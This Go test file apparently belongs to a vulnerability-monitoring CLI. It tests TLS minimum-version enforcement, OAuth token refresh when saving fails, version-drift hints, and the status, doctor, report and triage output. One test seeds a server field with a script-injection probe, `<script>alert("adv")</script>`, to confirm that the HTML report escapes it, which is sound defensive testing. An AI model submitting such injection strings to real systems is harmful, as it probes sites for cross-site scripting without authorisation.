		code, _, errOut := h.run("upgrade", "--download-url", srv.URL, "--target", target, "--client-tls-min-version", "1.3")
		if code == 0 || !strings.Contains(errOut, "protocol version") {
			t.Fatalf("upgrade code=%d stderr=%s", code, errOut)
		}
	})
}

type tlsTestLogBuffer struct {
	mu  sync.Mutex
	buf bytes.Buffer
}

func (b *tlsTestLogBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.Write(p)
}

func (b *tlsTestLogBuffer) String() string {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.String()
}

func startTLS12OnlyLoggedServer(t *testing.T) (*httptest.Server, *tlsTestLogBuffer) {
	t.Helper()
	logs := &tlsTestLogBuffer{}
	srv := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{}`))
	}))
	srv.Config.ErrorLog = log.New(logs, "", 0)
	srv.TLS = netutil.ServerTLSConfigWithMinVersion(tls.VersionTLS12)
	srv.TLS.MaxVersion = tls.VersionTLS12
	srv.StartTLS()
	t.Cleanup(srv.Close)
	return srv, logs
}

func TestLoginLogoutJoinClientTLSMinVersion(t *testing.T) {
	unsetTestEnv(t, "VULNFROG_CLIENT_TLS_MIN_VERSION")
	unsetTestEnv(t, "VULNFROG_URL")
	unsetTestEnv(t, "VULNFROG_API_KEY")
	unsetTestEnv(t, "VULNFROG_WORKSPACE")

	t.Run("login rejects invalid flag before network", func(t *testing.T) {
		hub := newTestHub(t)
		h := newCLI(t)
		code, _, errOut := h.run("login", "--url", hub.url(), "--key", "test-key", "--client-tls-min-version", "1.1")
		if code == 0 || !strings.Contains(errOut, "invalid TLS min version") {
			t.Fatalf("login invalid flag code=%d stderr=%s", code, errOut)
		}
		if reqs := hub.requestsFor("/api/v1/health"); len(reqs) != 0 {
			t.Fatalf("login invalid flag hit network: %d health requests", len(reqs))
		}
	})

	t.Run("logout rejects invalid flag before network", func(t *testing.T) {
		hub := newTestHub(t)
		h := newCLI(t)
		if err := saveConfigFile(h.configPath, CLIConfig{
			ServerURL: hub.url(), AccessToken: "at_1", RefreshToken: "rt_1",
		}); err != nil {
			t.Fatalf("seed config: %v", err)
		}
		code, _, errOut := h.run("logout", "--client-tls-min-version", "1.1")
		if code == 0 || !strings.Contains(errOut, "invalid TLS min version") {
			t.Fatalf("logout invalid flag code=%d stderr=%s", code, errOut)
		}
		if reqs := hub.requestsFor("/oauth/revoke"); len(reqs) != 0 {
			t.Fatalf("logout invalid flag hit network: %d revoke requests", len(reqs))
		}
		saved, err := loadConfigFile(h.configPath)
		if err != nil {
			t.Fatalf("load config: %v", err)
		}
		if saved.AccessToken != "at_1" || saved.RefreshToken != "rt_1" {
			t.Fatalf("logout invalid flag modified credentials: %+v", saved)
		}
	})

	t.Run("join rejects invalid flag before network", func(t *testing.T) {
		hub := newTestHub(t)
		h := newCLI(t)
		code, _, errOut := h.run("join", hub.url()+"/invite/vfi_abc", "--password", "pw", "--client-tls-min-version", "1.1")
		if code == 0 || !strings.Contains(errOut, "invalid TLS min version") {
			t.Fatalf("join invalid flag code=%d stderr=%s", code, errOut)
		}
		if reqs := hub.requestsFor("/api/v1/invites/accept"); len(reqs) != 0 {
			t.Fatalf("join invalid flag hit network: %d accept requests", len(reqs))
		}
	})

	t.Run("login enforces TLS 1.3", func(t *testing.T) {
		srv := startVersionLockedTLSServer(t, tls.VersionTLS12, tls.VersionTLS12)
		h := newCLI(t)
		code, _, errOut := h.run("login", "--url", srv.URL, "--key", "key", "--client-tls-min-version", "1.3")
		if code == 0 || !strings.Contains(errOut, "protocol version") {
			t.Fatalf("login TLS 1.3 code=%d stderr=%s", code, errOut)
		}
	})

	t.Run("join enforces TLS 1.3", func(t *testing.T) {
		srv := startVersionLockedTLSServer(t, tls.VersionTLS12, tls.VersionTLS12)
		h := newCLI(t)
		code, _, errOut := h.run("join", srv.URL+"/invite/vfi_abc", "--password", "pw", "--client-tls-min-version", "1.3")
		if code == 0 || !strings.Contains(errOut, "protocol version") {
			t.Fatalf("join TLS 1.3 code=%d stderr=%s", code, errOut)
		}
	})

	t.Run("logout enforces TLS 1.3", func(t *testing.T) {
		srv, logs := startTLS12OnlyLoggedServer(t)
		h := newCLI(t)
		if err := saveConfigFile(h.configPath, CLIConfig{
			ServerURL: srv.URL, AccessToken: "at_1", RefreshToken: "rt_1",
		}); err != nil {
			t.Fatalf("seed config: %v", err)
		}
		code, _, errOut := h.run("logout", "--client-tls-min-version", "1.3")
		if code != 0 {
			t.Fatalf("logout exit=%d stderr=%s", code, errOut)
		}
		var got string
		for i := 0; i < 200; i++ {
			got = logs.String()
			if strings.Contains(got, "only unsupported versions: [304]") {
				break
			}
			time.Sleep(5 * time.Millisecond)
		}
		if !strings.Contains(got, "only unsupported versions: [304]") {
			t.Fatalf("logout did not enforce TLS 1.3 against TLS 1.2-only server; server log=%q", got)
		}
	})

	t.Run("login preserves saved tls_min_version", func(t *testing.T) {
		hub := newTestHub(t)
		h := newCLI(t)
		if err := saveConfigFile(h.configPath, CLIConfig{
			ServerURL: hub.url(), APIKey: "old-key", TLSMinVersion: "1.3",
		}); err != nil {
			t.Fatalf("seed config: %v", err)
		}
		t.Setenv("VULNFROG_CLIENT_TLS_MIN_VERSION", "1.2")
		code, _, errOut := h.run("login", "--url", hub.url(), "--key", "new-key")
		if code != 0 {
			t.Fatalf("login exit=%d stderr=%s", code, errOut)
		}
		saved, err := loadConfigFile(h.configPath)
		if err != nil {
			t.Fatalf("load config: %v", err)
		}
		if saved.TLSMinVersion != "1.3" {
			t.Fatalf("saved tls_min_version = %q, want preserved 1.3", saved.TLSMinVersion)
		}
		if saved.APIKey != "new-key" {
			t.Fatalf("saved api_key = %q, want new-key", saved.APIKey)
		}
	})

	t.Run("logout preserves saved tls_min_version", func(t *testing.T) {
		hub := newTestHub(t)
		h := newCLI(t)
		if err := saveConfigFile(h.configPath, CLIConfig{
			ServerURL: hub.url(), APIKey: "key", TLSMinVersion: "1.3",
		}); err != nil {
			t.Fatalf("seed config: %v", err)
		}
		code, _, errOut := h.run("logout")
		if code != 0 {
			t.Fatalf("logout exit=%d stderr=%s", code, errOut)
		}
		saved, err := loadConfigFile(h.configPath)
		if err != nil {
			t.Fatalf("load config: %v", err)
		}
		if saved.TLSMinVersion != "1.3" {
			t.Fatalf("saved tls_min_version = %q, want preserved 1.3", saved.TLSMinVersion)
		}
	})

	t.Run("explicit empty client TLS env rejected", func(t *testing.T) {
		hub := newTestHub(t)
		h := newCLI(t)
		t.Setenv("VULNFROG_CLIENT_TLS_MIN_VERSION", "")
		code, _, errOut := h.run("status", "--url", hub.url(), "--key", "test-key")
		if code == 0 || !strings.Contains(errOut, "VULNFROG_CLIENT_TLS_MIN_VERSION") {
			t.Fatalf("explicit empty env code=%d stderr=%s", code, errOut)
		}
	})

	t.Run("device login preserves tls_min_version when config temporarily missing and honors intentional clear", func(t *testing.T) {
		for _, tc := range []struct {
			name    string
			mutate  func(t *testing.T, cfgPath string)
			wantTLS string
		}{
			{
				name: "missing config keeps pre-poll tls_min_version",
				mutate: func(t *testing.T, cfgPath string) {
					if err := os.Remove(cfgPath); err != nil {
						t.Fatalf("remove config: %v", err)
					}
				},
				wantTLS: "1.3",
			},
			{
				name: "existing config clearing tls_min_version is honored",
				mutate: func(t *testing.T, cfgPath string) {
					if err := saveConfigFile(cfgPath, CLIConfig{ServerURL: "https://hub.example.com"}); err != nil {
						t.Fatalf("rewrite config: %v", err)
					}
				},
				wantTLS: "",
			},
		} {
			t.Run(tc.name, func(t *testing.T) {
				var stdout, stderr bytes.Buffer
				cfgPath := filepath.Join(t.TempDir(), "config.yaml")
				if err := saveConfigFile(cfgPath, CLIConfig{ServerURL: "https://hub.example.com", TLSMinVersion: "1.3"}); err != nil {
					t.Fatalf("seed config: %v", err)
				}
				tc.mutate(t, cfgPath)
				app := &cliApp{stdout: &stdout, stderr: &stderr, configPath: cfgPath}
				code := app.saveDeviceLogin(context.Background(), nil, "https://hub.example.com", "", cfgPath, "1.3", OAuthTokenResponse{
					AccessToken:  "vfo_access",
					RefreshToken: "vfr_refresh",
					ExpiresIn:    3600,
				}, globalFlags{})
				if code != 0 {
					t.Fatalf("saveDeviceLogin exit=%d stderr=%s", code, stderr.String())
				}
				saved, err := loadConfigFile(cfgPath)
				if err != nil {
					t.Fatalf("load saved config: %v", err)
				}
				if saved.TLSMinVersion != tc.wantTLS {
					t.Fatalf("saved tls_min_version = %q, want %q", saved.TLSMinVersion, tc.wantTLS)
				}
			})
		}
	})
}

func TestTokenRefreshPersistFailurePropagatesAndPreservesDirtyMemory(t *testing.T) {
	var mu sync.Mutex
	var seenRefresh []string
	var callNum int
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/oauth/token":
			var body struct {
				RefreshToken string `json:"refresh_token"`
			}
			_ = json.NewDecoder(r.Body).Decode(&body)
			mu.Lock()
			seenRefresh = append(seenRefresh, body.RefreshToken)
			callNum++
			n := callNum
			mu.Unlock()
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(OAuthTokenResponse{
				AccessToken:  fmt.Sprintf("at_%d", n),
				RefreshToken: fmt.Sprintf("rt_%d", n),
				ExpiresIn:    3600,
			})
		case "/api/v1/overview":
			w.Header().Set("Content-Type", "application/json")
			_, _ = w.Write([]byte(`{}`))
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	// Unwritable config directory must surface errTokenPersist with actionable guidance instead of succeeding silently.
	roDir := filepath.Join(t.TempDir(), "ro")
	if err := os.MkdirAll(roDir, 0o700); err != nil {
		t.Fatalf("mkdir roDir: %v", err)
	}
	cfgPath := filepath.Join(roDir, "config.yaml")
	if err := saveConfigFile(cfgPath, CLIConfig{
		ServerURL:      srv.URL,
		AccessToken:    "at_0",
		RefreshToken:   "rt_0",
		TokenExpiresAt: time.Now().UTC().Add(10 * time.Second).Format(time.RFC3339),
	}); err != nil {
		t.Fatalf("seed config: %v", err)
	}
	if err := os.Chmod(roDir, 0o500); err != nil {
		t.Fatalf("chmod roDir: %v", err)
	}
	t.Cleanup(func() { _ = os.Chmod(roDir, 0o700) })

	if os.Geteuid() != 0 {
		h := newCLI(t)
		h.configPath = cfgPath
		h.app.configPath = cfgPath
		code, _, errOut := h.run("status")
		if code == 0 {
			t.Fatalf("expected non-zero exit when token persist fails")
		}
		requireContains(t, errOut, "OAuth token persistence failed")
		requireContains(t, errOut, "vulnfrog login")
	}

	// After a persist failure, tokensDirty must prevent a subsequent refresh from adopting the stale consumed disk token.
	cfgPath2 := filepath.Join(t.TempDir(), "config.yaml")
	if err := saveConfigFile(cfgPath2, CLIConfig{
		ServerURL:      srv.URL,
		AccessToken:    "at_stale",
		RefreshToken:   "rt_consumed",
		TokenExpiresAt: time.Now().UTC().Add(10 * time.Second).Format(time.RFC3339),
	}); err != nil {
		t.Fatalf("seed config2: %v", err)
	}
	mu.Lock()
	seenRefresh = nil
	callNum = 0
	mu.Unlock()

	c := newHubClient(srv.URL, "", nil)
	c.bearerToken = "at_stale"
	c.refreshToken = "rt_consumed"
	c.tokenExpiresAt = time.Now().UTC().Add(10 * time.Second)
	c.configPath = cfgPath2
	failSave := true
	c.onTokenRefresh = func(access, refresh string, expiresAt time.Time) error {
		if failSave {
			return errors.New("disk full")
		}
		return saveOAuthTokens(cfgPath2, access, refresh, expiresAt)
	}

	err := c.refreshTokens(context.Background())
	if !errors.Is(err, errTokenPersist) {
		t.Fatalf("first refreshTokens err = %v, want errTokenPersist", err)
	}
	failSave = false
	if err := c.refreshTokens(context.Background()); err != nil {
		t.Fatalf("second refreshTokens err = %v", err)
	}
	mu.Lock()
	got := append([]string(nil), seenRefresh...)
	mu.Unlock()
	if len(got) != 2 || got[0] != "rt_consumed" || got[1] != "rt_1" {
		t.Fatalf("refresh tokens sent = %v, want [rt_consumed rt_1]", got)
	}
}

func TestEvidenceConfidenceInStatusDoctorAndReport(t *testing.T) {
	hub := newTestHub(t)
	readyFalse := false
	hub.health.Ready = &readyFalse
	hub.health.ReadinessReasons = []string{"analysis queue saturated"}
	hub.health.EvidenceLevel = models.EvidenceLevelDegraded
	hub.health.AnalysisPending = 2
	hub.health.AnalysisFailed = 1
	hub.health.AdvisoryStatus = models.AdvisoryStatusDegraded
	hub.overview.EvidenceConfidence = &models.EvidenceConfidence{
		Level:                  models.EvidenceLevelDegraded,
		ObservedHosts:          2,
		TotalHosts:             3,
		AwaitingFirstSnapshot:  1,
		StaleHosts:             1,
		CollectorGaps:          1,
		AnalysisPending:        2,
		AnalysisFailed:         1,
		AdvisoryStatus:         models.AdvisoryStatusDegraded,
		AdvisoryLastError:      `<script>alert("adv")</script>`,
		RuntimeCaptureDropped:  4,
		RuntimeDeliveryDropped: 1,
		Reasons:                []string{"1 host awaiting first snapshot", "2 analysis jobs pending"},
	}

	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	// status prints Evidence Confidence line and reasons.
	code, out, _ := h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Evidence Confidence degraded (2/3 hosts observed, advisories degraded)")
	requireContains(t, out, "1 host awaiting first snapshot; 2 analysis jobs pending")

	// doctor preserves exact 5 checks and surfaces readiness/evidence details.
	code, out, _ = h.run(append([]string{"doctor", "--json"}, base...)...)
	requireCode(t, code, 0)
	var doc doctorBundle
	if err := json.Unmarshal([]byte(out), &doc); err != nil {
		t.Fatalf("decode doctor json: %v", err)
	}
	if len(doc.Checks) != 5 {
		t.Fatalf("doctor check count = %d, want 5", len(doc.Checks))
	}
	if doc.Server == nil || doc.Server.EvidenceLevel != models.EvidenceLevelDegraded || doc.Server.AnalysisFailed != 1 {
		t.Fatalf("doctor server evidence fields = %+v", doc.Server)
	}
	if doc.Fleet == nil || doc.Fleet.EvidenceLevel != models.EvidenceLevelDegraded || doc.Fleet.CollectorGaps != 1 {
		t.Fatalf("doctor fleet evidence fields = %+v", doc.Fleet)
	}

	// Offline HTML report renders Evidence Confidence card, escapes XSS, and stays offline.
	code, html, _ := h.run(append([]string{"report"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, html, "Evidence Confidence &amp; Operational Readiness")
	requireContains(t, html, "2/3 hosts observed")
	requireContains(t, html, "&lt;script&gt;alert(&#34;adv&#34;)&lt;/script&gt;")
	requireNotContains(t, html, `<script>alert("adv")</script>`)
	requireNotContains(t, html, "http://")
	requireNotContains(t, html, "https://")
}

func setTestHubAgentVersions(hub *testHub, versions map[string]string) {
	hosts := append([]models.Host(nil), hub.hosts...)
	for i := range hosts {
		if v, ok := versions[hosts[i].ID]; ok {
			hosts[i].AgentVersion = v
		}
	}
	hub.hosts = hosts
	hub.overview.Hosts = append([]models.Host(nil), hosts...)
}

func TestVersionDriftIsAgentOlderThanServer(t *testing.T) {
	t.Parallel()
	cases := []struct {
		agent, server string
		want          bool
	}{
		{"0.5.2", "0.6.0", true},
		{"v0.5.2", "0.6.0", true},
		{"0.6.0-rc.1", "0.6.0", true},
		{"0.6.0", "0.6.0", false},
		{"0.7.0", "0.6.0", false},
		{"0.6.1", "0.6.0", false},
		{"dev", "0.6.0", false},
		{"0.5.2", "dev", false},
		{"", "0.6.0", false},
	}
	for _, tc := range cases {
		if got := isAgentOlderThanServer(tc.agent, tc.server); got != tc.want {
			t.Errorf("isAgentOlderThanServer(%q, %q) = %t, want %t", tc.agent, tc.server, got, tc.want)
		}
	}
}

func TestStatusVersionDriftSuppressesHintWhenAgentsAheadOrUnparseable(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	setTestHubAgentVersions(hub, map[string]string{
		"hst_api1": "0.7.0",
		"hst_db1":  "main",
		"hst_api2": "0.6.0",
	})

	code, out, _ := h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Version Drift      2/3 hosts differ from server 0.6.0 (prod-api-1:0.7.0, db-internal:main)")
	requireNotContains(t, out, "run 'vulnfrog-agent upgrade'")

	code, out, _ = h.run(append([]string{"status", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"drifted_count": 2`)
	requireContains(t, out, `"outdated_count": 0`)
	requireNotContains(t, out, `"outdated": true`)

	setTestHubAgentVersions(hub, map[string]string{"hst_api2": "0.5.2"})
	code, out, _ = h.run(append([]string{"status"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Version Drift      3/3 hosts differ from server 0.6.0 (prod-api-1:0.7.0, db-internal:main, prod-api-2:0.5.2) - run 'vulnfrog-agent upgrade'")

	code, out, _ = h.run(append([]string{"status", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"drifted_count": 3`)
	requireContains(t, out, `"outdated_count": 1`)
	requireContains(t, out, `"outdated": true`)
}

func TestHostsVersionDriftOutdatedHint(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	setTestHubAgentVersions(hub, map[string]string{
		"hst_api1": "0.7.0",
		"hst_db1":  "main",
		"hst_api2": "0.5.2",
	})

	code, out, _ := h.run(append([]string{"hosts"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "0.5.2 [DRIFT]")
	requireContains(t, out, "Version drift: 1 host(s) older than server 0.6.0 - run 'vulnfrog-agent upgrade --from-server --restart' or enable opt-in auto-upgrade")

	code, out, _ = h.run(append([]string{"hosts", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	var report struct {
		DriftedCount  int `json:"drifted_count"`
		OutdatedCount int `json:"outdated_count"`
		Hosts         []struct {
			Host struct {
				Hostname string `json:"hostname"`
			} `json:"host"`
			VersionOutdated bool `json:"version_outdated"`
		} `json:"hosts"`
	}
	if err := json.Unmarshal([]byte(out), &report); err != nil {
		t.Fatalf("decode hosts json: %v\n%s", err, out)
	}
	if report.DriftedCount != 3 || report.OutdatedCount != 1 {
		t.Fatalf("counts = drifted %d outdated %d, want 3/1", report.DriftedCount, report.OutdatedCount)
	}
	outdatedByHost := map[string]bool{}
	for _, row := range report.Hosts {
		outdatedByHost[row.Host.Hostname] = row.VersionOutdated
	}
	if !outdatedByHost["prod-api-2"] || outdatedByHost["prod-api-1"] || outdatedByHost["db-internal"] {
		t.Fatalf("outdated host flags = %+v", outdatedByHost)
	}

	setTestHubAgentVersions(hub, map[string]string{
		"hst_api1": "0.7.0",
		"hst_db1":  "main",
		"hst_api2": "0.7.0",
	})
	code, out, _ = h.run(append([]string{"hosts"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "[DRIFT]")
	requireNotContains(t, out, "Version drift:")

	code, out, _ = h.run(append([]string{"hosts", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"drifted_count": 3`)
	requireNotContains(t, out, `"outdated_count"`)
	requireNotContains(t, out, `"version_outdated"`)
}

func TestDoctorVersionDriftOutdatedHint(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"doctor"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "1 host(s) differ from server 0.6.0 (1 outdated)")
	requireContains(t, out, "hint: run 'vulnfrog-agent upgrade --from-server --restart' on outdated hosts (or enable vulnfrog-agent-upgrade.timer)")

	code, out, _ = h.run(append([]string{"doctor", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	var doc doctorBundle
	if err := json.Unmarshal([]byte(out), &doc); err != nil {
		t.Fatalf("decode doctor json: %v\n%s", err, out)
	}
	if doc.Fleet == nil || doc.Fleet.Drifted != 1 || doc.Fleet.Outdated != 1 {
		t.Fatalf("doctor fleet drift = %+v", doc.Fleet)
	}
	if len(doc.Fleet.OutdatedHosts) != 1 || doc.Fleet.OutdatedHosts[0] != "prod-api-2=0.5.2" {
		t.Fatalf("doctor fleet outdated_hosts = %+v", doc.Fleet.OutdatedHosts)
	}
	var fleetHint string
	for _, check := range doc.Checks {
		if strings.HasPrefix(check.Name, "Fleet Status") {
			fleetHint = check.Hint
			if !strings.Contains(check.Detail, "differ from server") || !strings.Contains(check.Detail, "outdated") {
				t.Fatalf("doctor fleet detail = %q", check.Detail)
			}
		}
	}
	if fleetHint != "run 'vulnfrog-agent upgrade --from-server --restart' on outdated hosts (or enable vulnfrog-agent-upgrade.timer)" {
		t.Fatalf("doctor fleet hint = %q", fleetHint)
	}

	setTestHubAgentVersions(hub, map[string]string{
		"hst_api1": "0.6.0",
		"hst_db1":  "main",
		"hst_api2": "0.7.0",
	})
	code, out, _ = h.run(append([]string{"doctor"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "2 host(s) differ from server 0.6.0")
	requireNotContains(t, out, "vulnfrog-agent upgrade")
	requireNotContains(t, out, "vulnfrog-agent-upgrade.timer")

	code, out, _ = h.run(append([]string{"doctor", "--json"}, base...)...)
	requireCode(t, code, 0)
	doc = doctorBundle{}
	if err := json.Unmarshal([]byte(out), &doc); err != nil {
		t.Fatalf("decode doctor json: %v\n%s", err, out)
	}
	if doc.Fleet == nil || doc.Fleet.Drifted != 2 || doc.Fleet.Outdated != 0 || len(doc.Fleet.OutdatedHosts) != 0 {
		t.Fatalf("doctor fleet ahead drift = %+v", doc.Fleet)
	}
	for _, check := range doc.Checks {
		if strings.HasPrefix(check.Name, "Fleet Status") && check.Hint != "" {
			t.Fatalf("unexpected doctor fleet hint when no outdated hosts: %q", check.Hint)
		}
	}
}

func TestHostsSuppressesOutdatedWhenServerVersionUnavailable(t *testing.T) {
	t.Run("health endpoint fails", func(t *testing.T) {
		hub := newTestHub(t)
		hub.failPaths = map[string]bool{"/api/v1/health": true}
		h := newCLI(t)
		base := []string{"--url", hub.url(), "--key", "test-key"}

		code, out, _ := h.run(append([]string{"hosts"}, base...)...)
		requireCode(t, code, 0)
		requireContains(t, out, "0.5.2 [DRIFT]")
		requireNotContains(t, out, "Version drift:")
		requireNotContains(t, out, "vulnfrog-agent upgrade")

		code, out, _ = h.run(append([]string{"hosts", "--json"}, base...)...)
		requireCode(t, code, 0)
		requireValidJSON(t, out)
		requireContains(t, out, `"version_drift": true`)
		requireNotContains(t, out, `"outdated_count"`)
		requireNotContains(t, out, `"version_outdated"`)
	})

	t.Run("health version unparseable", func(t *testing.T) {
		hub := newTestHub(t)
		hub.health.Version = "main"
		h := newCLI(t)
		base := []string{"--url", hub.url(), "--key", "test-key"}

		code, out, _ := h.run(append([]string{"hosts"}, base...)...)
		requireCode(t, code, 0)
		requireContains(t, out, "0.5.2 [DRIFT]")
		requireNotContains(t, out, "Version drift:")
		requireNotContains(t, out, "vulnfrog-agent upgrade")

		code, out, _ = h.run(append([]string{"hosts", "--json"}, base...)...)
		requireCode(t, code, 0)
		requireValidJSON(t, out)
		requireNotContains(t, out, `"outdated_count"`)
		requireNotContains(t, out, `"version_outdated"`)
	})
}

func TestTriageCLISummaryIncludesUnknownCount(t *testing.T) {
	hub := newTestHub(t)
	hub.triage.Summary = models.TriageSummary{TotalHosts: 1, Unknown: 1}
	hub.triage.Hosts = []models.TriageHostResult{{
		HostID: "hst_nosnap", Hostname: "nosnap-host", HostStatus: models.HostStatusOnline,
		Verdict: models.VerdictUnknown, Reasons: []string{"No snapshot is available for this host, so exposure cannot be verified."},
	}}
	h := newCLI(t)
	code, out, _ := h.run("triage", "--cve", "CVE-2024-6387", "--url", hub.url(), "--key", "test-key")
	requireCode(t, code, 0)
	requireContains(t, out, "1 UNKNOWN")
	requireContains(t, out, "(1 hosts)")
}
